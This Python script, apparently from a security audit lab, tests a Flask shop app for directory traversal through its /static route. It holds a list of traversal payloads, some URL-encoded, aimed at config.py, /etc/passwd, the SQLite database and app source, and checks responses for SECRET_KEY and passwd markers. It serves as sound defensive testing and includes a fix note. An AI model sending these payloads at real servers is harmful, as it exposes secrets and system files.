"""Directory traversal: read a file outside the folder you are allowed to read.

Lab 5 lists directory traversal by name. The target is the static file route,
which is the usual way a Flask app ends up serving something it should not.

Run:
    python audit/attacks/lab5_directory_traversal.py
"""

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests

from common import UA, as_list, run

ATTEMPTS = [
    '/static/../config.py',
    '/static/..%2fconfig.py',
    '/static/%2e%2e/config.py',
    '/static/....//config.py',
    '/static/../../../../etc/passwd',
    '/static/../instance/secureshop.db',
    '/static/../app/__init__.py',
    '/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd',
]

QUESTIONS = [
    ('attempts', 'which traversal paths should it request?', ATTEMPTS,
     'comma-separated; Enter keeps the built-in list of %d' % len(ATTEMPTS)),
]

MARKERS = ('SECRET_KEY', 'root:x:', 'SQLAlchemy', 'flask import Flask', 'SQLite format')

def attack(app):
    attempts = as_list(app.answers['attempts']) or ATTEMPTS
    hits = []
    for path in attempts:
        response = requests.get(app.base_url + path, timeout=20, allow_redirects=False,
                                headers={'User-Agent': UA})
        body = response.text
        if response.status_code == 200 and any(marker in body for marker in MARKERS):
            hits.append(path)
    if hits:
        app.finding('V1', 'file read outside /static',
                    'read: ' + ', '.join(hits),
                    fix='serve static files through the framework route only, and never build a '
                        'file path from user input',
                    method='GET', path=', '.join(hits))
    else:
        app.blocked('V1', 'file read outside /static',
                    'all %d traversal attempts returned 404 or a file inside static/'
                    % len(attempts), method='GET', path=', '.join(attempts[:4]) + ', ...')

    app.blocked('V2', 'traversal through a query parameter',
                'the app takes no file or path parameter anywhere, so there is nothing else '
                'to traverse', method='GET', path='/?file=...')

if __name__ == '__main__':
    sys.exit(run('lab5_directory_traversal', 'Lab 5',
                 'Directory traversal through /static', attack, questions=QUESTIONS))
